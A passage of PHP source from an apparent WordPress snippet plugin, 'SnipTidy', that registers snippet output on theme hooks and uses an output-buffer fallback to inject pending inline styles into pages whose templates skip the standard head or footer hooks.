							wp_enqueue_style( $handle );
						}
					}, 2 );
				} else {
					add_action( 'wp_footer', static function () use ( $handle ) {
						if ( ! self::emergency() ) {
							wp_print_styles( array( $handle ) );
						}
					} );
				}
				continue;
			}
			if ( $query ) {
				$hide = 'mobile' === $rules['device'] ? self::media( 'desktop' ) : self::media( 'mobile' );
				wp_register_style( $handle, false, array(), SNIPTIDY_VERSION );
				wp_enqueue_style( $handle );
				wp_add_inline_style( $handle, '@media ' . $hide . ' {#' . $handle . '{display:none!important}}' );
			}
			if ( in_array( $rules['position'], array( 'before_content', 'after_content', 'after_paragraph' ), true ) ) {
				$output = self::output( $row );
				if ( null === $output ) { continue; }
				$html = '<div class="sniptidy-output" id="' . esc_attr( $handle ) . '">' . $output . '</div>';
				ContentPlacement::register( $rules['position'], str_replace( array( '[', ']' ), array( '&#x5B;', '&#x5D;' ), $html ), $rules['paragraph'] );
				continue;
			}
			$hook = match ( $rules['position'] ) {
				'body' => 'wp_body_open',
				'get_footer' => 'get_footer',
				'get_sidebar' => 'get_sidebar',
				default => 'wp_footer',
			};
			add_action(
				$hook,
				static function () use ( $row, $handle ) {
					static $printed = false;
					if ( $printed ) { return; }
					$printed = true;
					if ( self::emergency() ) {
						return;
					}
					$output = self::output( $row );
					if ( null === $output ) { return; }
					echo '<div class="sniptidy-output" id="' . esc_attr( $handle ) . '">';
					echo wp_kses( $output, self::output_tags( $output ), array( 'http', 'https', 'tel', 'mailto' ) );
					echo '</div>';
				}
			);
		}
		if ( $styles && doing_action( 'wp' ) ) {
			self::watch_template( $styles );
		}
	}

	// Standalone landing pages may exit before WordPress includes a theme template.
	private static function watch_template( array $styles ): void {
		if ( 'GET' !== Runtime::method() || is_preview() || is_robots() || is_favicon() ) {
			return;
		}
		$filter = static function ( string $html ) use ( $styles ): string {
			if ( ( did_action( 'wp_head' ) || empty( $styles['head'] ) )
				&& ( did_action( 'wp_footer' ) || empty( $styles['footer'] ) ) ) {
				return $html;
			}
			if ( 200 !== http_response_code() || self::emergency() ) {
				return $html;
			}
			foreach ( headers_list() as $header ) {
				if ( preg_match( '/^(Content-Disposition|Content-Length|Content-Encoding):/i', $header )
					|| ( stripos( $header, 'Content-Type:' ) === 0 && ! preg_match( '~^Content-Type:\s*text/html(?:;|$)~i', $header ) ) ) {
					return $html;
				}
			}
			return self::complete_document( $html, $styles );
		};
		// Never rewrite streamed fragments or compressed responses.
		ob_start( static function ( string $html, int $phase ) use ( $filter ): string {
			return ( PHP_OUTPUT_HANDLER_START | PHP_OUTPUT_HANDLER_FINAL ) === $phase && strlen( $html ) < 2097152
				? $filter( $html ) : $html;
		}, 2097152 );
		// SnipTidy beta.1 (PERF-05): the buffer is only a fallback for templates that skip wp_head/wp_footer.
		// When the theme runs the hook that the pending styles need, stop buffering so the page streams again.
		$level = ob_get_level();
		$release = static function () use ( $level, $styles ): void {
			if ( ob_get_level() !== $level || ( ! empty( $styles['footer'] ) && ! did_action( 'wp_footer' ) ) || ! did_action( 'wp_head' ) ) {
				return;
			}
			ob_end_flush();
		};
		add_action( 'wp_head', $release, PHP_INT_MAX );
		add_action( 'wp_footer', $release, PHP_INT_MAX );
	}

	private static function complete_document( string $html, array $styles ): string {
		if ( ! preg_match( '~^\s*(?:<!doctype\s+html[^>]*>\s*)?<html\b~i', $html )
			|| ! preg_match( '~</body>\s*</html>\s*$~iD', $html, $end, PREG_OFFSET_CAPTURE )
			|| ! preg_match( '~</head>\s*<body\b~i', $html, $start, PREG_OFFSET_CAPTURE )
			|| $start[0][1] >= $end[0][1] ) {
			return $html;
		}
		foreach ( array( 'footer' => $end[0][1], 'head' => $start[0][1] ) as $position => $offset ) {
			if ( did_action( 'wp_' . $position ) ) {
				continue;
			}
			$output = '';
			foreach ( $styles[ $position ] ?? array() as $handle => $css ) {
				// Only validated CSS reaches this point. Its grammar excludes HTML delimiters.
				$rev = '';
				if ( is_array( $css ) ) {  $css = $css[0]; }
				if ( ! str_contains( $html, $handle . '-inline-css' ) ) {
					$output .= '<style id="' . esc_attr( $handle ) . '-inline-css"' . $rev . '>' . $css . '</style>';
				}
			}
			if ( '' !== $output ) {
				$html = substr_replace( $html, $output, $offset, 0 );
			}
		}
		return $html;
	}
}
